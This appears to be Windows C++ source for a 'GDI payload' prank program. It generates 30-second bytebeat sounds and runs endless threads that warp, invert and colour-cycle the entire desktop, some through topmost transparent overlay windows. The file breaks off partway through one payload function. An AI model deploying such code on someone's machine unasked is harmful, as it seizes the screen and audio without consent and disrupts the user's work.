typedef struct IUnknown IUnknown;
#include <Windows.h>
#include <windowsx.h>
#include <vector>
#define _USE_MATH_DEFINES 1
#include <cmath>
#include <math.h>
#include <time.h>
#pragma comment(lib, "Msimg32.lib")
#pragma comment(lib, "winmm.lib")
static ULONGLONG an, ar;
int randy() { return an = ar, an ^= 0x8ebf635bee3c6d25, an ^= an << 5 | an >> 26, an *= 0xf3e05ca5c43e376b, ar = an, an & 0x7fffffff; }

typedef union _RGBQUAD {
    COLORREF rgb;
    struct {
        BYTE b;
        BYTE g;
        BYTE r;
        BYTE Reserved;
    };
}_RGBQUAD, * PRGBQUAD;

typedef struct
{
    FLOAT h;
    FLOAT s;
    FLOAT l;
} HSL;

namespace Colors
{
    HSL rgb2hsl(RGBQUAD rgb)
    {
        HSL hsl;

        BYTE r = rgb.rgbRed;
        BYTE g = rgb.rgbGreen;
        BYTE b = rgb.rgbBlue;

        FLOAT _r = (FLOAT)r / 255.f;
        FLOAT _g = (FLOAT)g / 255.f;
        FLOAT _b = (FLOAT)b / 255.f;

        FLOAT rgbMin = min(min(_r, _g), _b);
        FLOAT rgbMax = max(max(_r, _g), _b);

        FLOAT fDelta = rgbMax - rgbMin;
        FLOAT deltaR;
        FLOAT deltaG;
        FLOAT deltaB;

        FLOAT h = 0.f;
        FLOAT s = 0.f;
        FLOAT l = (FLOAT)((rgbMax + rgbMin) / 2.f);

        if (fDelta != 0.f)
        {
            s = l < .5f ? (FLOAT)(fDelta / (rgbMax + rgbMin)) : (FLOAT)(fDelta / (2.f - rgbMax - rgbMin));
            deltaR = (FLOAT)(((rgbMax - _r) / 6.f + (fDelta / 2.f)) / fDelta);
            deltaG = (FLOAT)(((rgbMax - _g) / 6.f + (fDelta / 2.f)) / fDelta);
            deltaB = (FLOAT)(((rgbMax - _b) / 6.f + (fDelta / 2.f)) / fDelta);

            if (_r == rgbMax)      h = deltaB - deltaG;
            else if (_g == rgbMax) h = (1.f / 3.f) + deltaR - deltaB;
            else if (_b == rgbMax) h = (2.f / 3.f) + deltaG - deltaR;
            if (h < 0.f)           h += 1.f;
            if (h > 1.f)           h -= 1.f;
        }

        hsl.h = h;
        hsl.s = s;
        hsl.l = l;
        return hsl;
    }

    RGBQUAD hsl2rgb(HSL hsl)
    {
        RGBQUAD rgb;

        FLOAT r = hsl.l;
        FLOAT g = hsl.l;
        FLOAT b = hsl.l;

        FLOAT h = hsl.h;
        FLOAT sl = hsl.s;
        FLOAT l = hsl.l;
        FLOAT v = (l <= .5f) ? (l * (1.f + sl)) : (l + sl - l * sl);

        FLOAT m;
        FLOAT sv;
        FLOAT fract;
        FLOAT vsf;
        FLOAT mid1;
        FLOAT mid2;

        INT sextant;

        if (v > 0.f)
        {
            m = l + l - v;
            sv = (v - m) / v;
            h *= 6.f;
            sextant = (INT)h;
            fract = h - sextant;
            vsf = v * sv * fract;
            mid1 = m + vsf;
            mid2 = v - vsf;

            switch (sextant)
            {
            case 0:
                r = v;
                g = mid1;
                b = m;
                break;
            case 1:
                r = mid2;
                g = v;
                b = m;
                break;
            case 2:
                r = m;
                g = v;
                b = mid1;
                break;
            case 3:
                r = m;
                g = mid2;
                b = v;
                break;
            case 4:
                r = mid1;
                g = m;
                b = v;
                break;
            case 5:
                r = v;
                g = m;
                b = mid2;
                break;
            }
        }

        rgb.rgbRed = (BYTE)(r * 255.f);
        rgb.rgbGreen = (BYTE)(g * 255.f);
        rgb.rgbBlue = (BYTE)(b * 255.f);

        return rgb;
    }
}

int stage = 0;
int r = 0, g = 0, b = 0;
COLORREF Hue(int shift) { //credits to Malsteve527 for the Hue function
    switch (stage) {
    case 0:
        r = 255;
        b = 0;
        g < 255 ? g += shift : stage++;
        break;
    case 1:
        g = 255;
        b = 0;
        r > 0 ? r -= shift : stage++;
        break;
    case 2:
        g = 255;
        r = 0;
        b < 255 ? b += shift : stage++;
        break;
    case 3:
        b = 255;
        r = 0;
        g > 0 ? g -= shift : stage++;
        break;
    case 4:
        b = 255;
        g = 0;
        r < 255 ? r += shift : stage++;
        break;
    case 5:
        r = 255;
        g = 0;
        b > 0 ? b -= shift : stage = 0;
        break;
    }

    return RGB(r, g, b);
}

void sound1() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            (((((t >> 12 | t >> 11)) & t) * t) >> 8)
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound2() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            (t * (t >> 9 | t) + t >> 3)
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound3() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            ((t * (42 * t >> 17 | t | t ^ t) + t) >> 1)
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound4() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            (((((t >> 12 | t >> 11)) ^ t) * t) >> 8)
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound5() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            ((t / 4 >> t / 4 | t >> 2) * 5)
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound6() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            t * ((t / 4 * t / 4 | t >> 9 | t >> 8))
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound7() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            (((((t * (t >> 2 & t >> 10) & t >> 5 | t >> 4 | t >> 8) * (t >> 11)))))
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound8() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            ((t + (t >> 3 | t >> 4 | t >> 9) + (t >> 11 & t << 2) ^ 2 * (t >> 16 | t | t >> 7) + 32 * (t >> t & 32)))
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound9() {
    const int sample_rate = 48000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            (t * (4 + (1 ^ 3 & t >> 3)) * (5 + (3 & t >> 1 | t >> 8)) >> (3 & t >> 9 | t >> 6) | t)
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

void sound10() {
    const int sample_rate = 12000;
    const int channels = 1;
    const int bits_per_sample = 8;
    const int data_size = sample_rate * 30;

    BYTE* data = new BYTE[data_size];
    for (int t = 2; t < data_size; ++t) {
        data[t] = static_cast<BYTE>(
            (t * ((t >> 12 & t >> 8) >> (t >> 20 & t >> 12)))
            );
    }

    uint32_t total_size = 44 + data_size;
    BYTE* wav = new BYTE[total_size];
    BYTE* ptr = wav;

    auto write = [&](const void* src, size_t size) {
        memcpy(ptr, src, size);
        ptr += size;
        };

    write("RIFF", 4);
    uint32_t chunk_size = total_size - 8;
    write(&chunk_size, 4);
    write("WAVE", 4);

    write("fmt ", 4);
    uint32_t subchunk1_size = 16;
    write(&subchunk1_size, 4);
    uint16_t audio_format = 1;
    write(&audio_format, 2);
    uint16_t num_channels = channels;
    write(&num_channels, 2);
    uint32_t sample_rate_dw = sample_rate;
    write(&sample_rate_dw, 4);
    uint32_t byte_rate = sample_rate * channels * bits_per_sample / 8;
    write(&byte_rate, 4);
    uint16_t block_align = channels * bits_per_sample / 8;
    write(&block_align, 2);
    uint16_t bits_per_sample_w = bits_per_sample;
    write(&bits_per_sample_w, 2);

    write("data", 4);
    uint32_t subchunk2_size = data_size;
    write(&subchunk2_size, 4);
    write(data, data_size);

    PlaySoundA(reinterpret_cast<LPCSTR>(wav), NULL, SND_MEMORY | SND_SYNC);

    delete[] data;
    delete[] wav;
}

DWORD WINAPI payload1(LPVOID lpParam) {
    RECT rect; POINT lpt[3];
    while (true) {
        HDC hdc = GetDC(0);
        int w = GetSystemMetrics(0);
        int h = GetSystemMetrics(1);
        GetWindowRect(GetDesktopWindow(), &rect);
        for (int z = 0; z < 25; ++z) {
            lpt[0].x = rect.left; lpt[0].y = rect.top + 50;
            lpt[1].x = rect.right; lpt[1].y = rect.top;
            lpt[2].x = rect.left; lpt[2].y = rect.bottom;
            PlgBlt(hdc, lpt, hdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
        }
        for (int z = 0; z < 25; ++z) {
            lpt[0].x = rect.left; lpt[0].y = rect.top;
            lpt[1].x = rect.right - 150; lpt[1].y = rect.top;
            lpt[2].x = rect.left; lpt[2].y = rect.bottom;
            PlgBlt(hdc, lpt, hdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
        }
        for (int z = 0; z < 25; ++z) {
            lpt[0].x = rect.left; lpt[0].y = rect.top;
            lpt[1].x = rect.right; lpt[1].y = rect.top + 100;
            lpt[2].x = rect.left; lpt[2].y = rect.bottom;
            PlgBlt(hdc, lpt, hdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
        }
        for (int z = 0; z < 25; ++z) {
            lpt[0].x = rect.left; lpt[0].y = rect.top;
            lpt[1].x = rect.right; lpt[1].y = rect.top;
            lpt[2].x = rect.left; lpt[2].y = rect.bottom - 150;
            PlgBlt(hdc, lpt, hdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
        }
        for (int z = 0; z < 25; ++z) {
            lpt[0].x = rect.left; lpt[0].y = rect.top - 50;
            lpt[1].x = rect.right - 150; lpt[1].y = rect.top;
            lpt[2].x = rect.left - 100; lpt[2].y = rect.bottom - 110;
            PlgBlt(hdc, lpt, hdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
        }
        for (int z = 0; z < 25; ++z) {
            lpt[0].x = rect.left - 100; lpt[0].y = rect.top;
            lpt[1].x = rect.right - 100; lpt[1].y = rect.top - 120;
            lpt[2].x = rect.left + 100; lpt[2].y = rect.bottom;
            PlgBlt(hdc, lpt, hdc, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, 0, 0, 0);
        }
        ReleaseDC(0, hdc);
    }
}

DWORD WINAPI payload1_2(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    int time = GetTickCount();
    int z = 0;
    _RGBQUAD* data = (_RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(_RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0;; i++, i %= 3) {
        HDC desk = GetDC(NULL);
        HDC hdcdc = CreateCompatibleDC(desk);
        HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
        SelectObject(hdcdc, hbm);
        BitBlt(hdcdc, 0, 0, w, h, desk, 0, 0, NOTSRCCOPY);
        GetBitmapBits(hbm, w * h * 4, data);
        int v = 0;
        BYTE byte = 0;
        if ((GetTickCount() - time) > 60000)
            byte = rand() % 0xff;
        for (int i = 0; w * h > i; i++) {
            if (!(i % h) && !(rand() % 2))
                v = rand() % 3;
            int x = i % w, y = i / h;
            *((BYTE*)data + 4 * i + v) += (((x ^ (y + (z * z))) / 10) + z * 9) / 25;
        }
        SetBitmapBits(hbm, w * h * 4, data);
        BitBlt(desk, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
        z++;
        DeleteObject(hbm);
        DeleteObject(hdcdc);
        DeleteObject(desk);
    }
    return 0;
}

DWORD WINAPI payload1Re(LPVOID lpParam)
{
    while (true) // Thats why i finally understand how to code this ngl
    {
        InvalidateRect(0, 0, NULL);
        Sleep(500);
    }
}

DWORD WINAPI postpayload2(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(0);
        int w = GetSystemMetrics(0);
        int h = GetSystemMetrics(1);
        int x = rand() % w;
        int y = rand() % h;
        int size = 300 + rand() % 100;
        int dist = 10 - rand() % 21;
        int dist2 = 10 - rand() % 21;
        int dist3 = 10 - rand() % 21;
        int dist4 = 10 - rand() % 21;
        BitBlt(hdc, x + dist, y + dist2, size, size, hdc, x + dist3, y + dist4, SRCPAINT);
        BitBlt(hdc, rand() % 2, rand() % 2, w, h, hdc, rand() % 2, rand() % 2, SRCCOPY);
        ReleaseDC(0, hdc);
    }
}

DWORD WINAPI Layered2(LPVOID lpParam) {
    HINSTANCE hInstance = GetModuleHandle(NULL);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    HWND hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TRANSPARENT | WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"static",
        L"gdi distortion",
        WS_POPUP,
        0, 0, w, h,
        NULL, NULL, hInstance, NULL
    );

    HDC hdc = GetDC(NULL);
    HDC memDC = CreateCompatibleDC(hdc);

    RGBQUAD* rgbquad = NULL;

    int time = GetTickCount();

    BITMAPINFO bmi = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    void* bits = NULL;
    HBITMAP hBitmap = CreateDIBSection(hdc, &bmi, DIB_RGB_COLORS, &bits, NULL, 0);
    SelectObject(memDC, hBitmap);

    POINT ptSrc = { 0, 0 };
    SIZE sizeWnd = { w, h };
    POINT ptDst = { 0, 0 };

    BLENDFUNCTION blend = { 0, 0, 255, 0 };

    int t = 0;
    RGBQUAD* buffer = (RGBQUAD*)bits;

    double angle = 0.f;

    while (1)
    {
        HBRUSH brush = CreateSolidBrush(RGB(rand() % 255, rand() % 255, rand() % 255));
        SelectObject(memDC, brush);

        RGBQUAD rgbquadCopy;

        ShowWindow(hwnd, SW_SHOW);
        SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, w, h, SWP_SHOWWINDOW | SWP_NOACTIVATE);

        BitBlt(memDC, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

        for (int y = 0; y < h; ++y)
        {
            for (int x = 0; x < w; ++x)
            {
                int index = y * w + x;

                int cx = (x - (w / 2));
                int cy = (y - (h / 2));

                int zx = cos(angle) * cx - sin(angle) * cy;
                int zy = sin(angle) * cx + cos(angle) * cy;

                int fx = x + asin(sin(y / 100.f) * 25 + (t * 5));
                int fy = y + asin(sin(x / 100.f) * 25 + (t * 5));

                buffer[index].rgbRed += fx + fy;
                buffer[index].rgbGreen += (fx & (fy + zy)) / 3 + t;
                buffer[index].rgbBlue += (fx + fy) / 2 + t * 2;
            }
        }

        for (int y = 0; y < h; ++y)
        {
            for (int x = 0; x < w; ++x)
            {
                int index = y * w + x;

                HSL hsl = Colors::rgb2hsl(buffer[index]);

                int fx = t * 10;

                hsl.h = (FLOAT)fmod((DOUBLE)hsl.h + (DOUBLE)(fx + x) / 360.0 + 0.09, 1.0);
                hsl.s = 1.f;

                buffer[index] = Colors::hsl2rgb(hsl);
            }
        }

        angle = t * 0.01f;

        UpdateLayeredWindow(hwnd, hdc, &ptDst, &sizeWnd, memDC, &ptSrc, 0, &blend, ULW_ALPHA);

        t++;
    }

    DeleteObject(hBitmap);
    DeleteDC(memDC);
    ReleaseDC(NULL, hdc);
    DestroyWindow(hwnd);

    return 0;
}

LRESULT CALLBACK VoltizerWndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    if (msg == WM_DESTROY) {
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProc(hwnd, msg, wParam, lParam);
}

DWORD WINAPI voltizerpost3(LPVOID lpParam) { // Voltin
    HINSTANCE hInst = GetModuleHandle(NULL);
    const wchar_t* className = L"VoltizerLayeredWnd";

    WNDCLASSW wc = {};
    wc.lpfnWndProc = VoltizerWndProc;
    wc.hInstance = hInst;
    wc.lpszClassName = className;
    RegisterClassW(&wc);

    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    HWND hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TRANSPARENT | WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        className,
        L"",
        WS_POPUP,
        0, 0, w, h,
        NULL, NULL, hInst, NULL
    );

    ShowWindow(hwnd, SW_SHOWNOACTIVATE);

    const float nTicks = 60.0f;
    float t = 0.0f;
    float x = w * 0.5f;
    float y = h * 0.5f;
    float vx = 24.0f;
    float vy = 17.0f;

    HANDLE hHeap = GetProcessHeap();
    MSG msg = {};

    while (true) {
        while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
            if (msg.message == WM_QUIT) {
                DestroyWindow(hwnd);
                return 0;
            }
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }

        w = GetSystemMetrics(SM_CXSCREEN);
        h = GetSystemMetrics(SM_CYSCREEN);
        HDC hdcScreen = GetDC(NULL);

        x += vx;
        y += vy;
        if (x < 0.0f) { x = 0.0f; vx = -vx; }
        if (x > w) { x = (float)w; vx = -vx; }
        if (y < 0.0f) { y = 0.0f; vy = -vy; }
        if (y > h) { y = (float)h; vy = -vy; }

        HDC hdcMem = CreateCompatibleDC(hdcScreen);

        BITMAPINFO bmi = {};
        bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
        bmi.bmiHeader.biWidth = w;
        bmi.bmiHeader.biHeight = -h;
        bmi.bmiHeader.biPlanes = 1;
        bmi.bmiHeader.biBitCount = 32;
        bmi.bmiHeader.biCompression = BI_RGB;

        void* pvBits = NULL;
        HBITMAP hBmp = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, &pvBits, NULL, 0);
        HGDIOBJ oldBmp = SelectObject(hdcMem, hBmp);

        BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, NOTSRCCOPY);

        int nSides = (rand() % 2) + 5;
        int nExp = (rand() % nSides) + 1;
        int nRadius = (rand() % 400) + 500;
        int step = nRadius / 10;
        if (step < 1) step = 1;

        float nX = x + (float)sin(t / nTicks) * (w * 0.25f);
        float nY = y + (float)cos(t / (nTicks * 0.7f)) * (h * 0.25f);

        POINT* aPoints = (POINT*)HeapAlloc(hHeap, HEAP_ZERO_MEMORY, nSides * sizeof(POINT));
        DWORD* pixels = (DWORD*)pvBits;
        if (aPoints && pixels) {
            HRGN polyMask = CreateRectRgn(0, 0, 0, 0);
            for (INT j = 0; j < nRadius; j += step) {
                for (INT i = 0; i < nSides; ++i) {
                    float angle = ((float)M_PI * 2.0f / (float)nSides) * (float)i * (float)nExp +
                        t * (float)M_PI / 100.0f;

                    int cx = (int)(sin(angle) * (float)j + nX);
                    int cy = (int)(cos(angle) * (float)j + nY);

                    aPoints[i] = { cx, cy };
                }

                HRGN hRegion = CreatePolygonRgn(aPoints, nSides, WINDING);
                if (hRegion) {
                    CombineRgn(polyMask, polyMask, hRegion, RGN_XOR);
                    DeleteObject(hRegion);
                }
            }

            DWORD rgnBytes = GetRegionData(polyMask, 0, NULL);
            BYTE* mask = (BYTE*)HeapAlloc(hHeap, HEAP_ZERO_MEMORY, w * h);
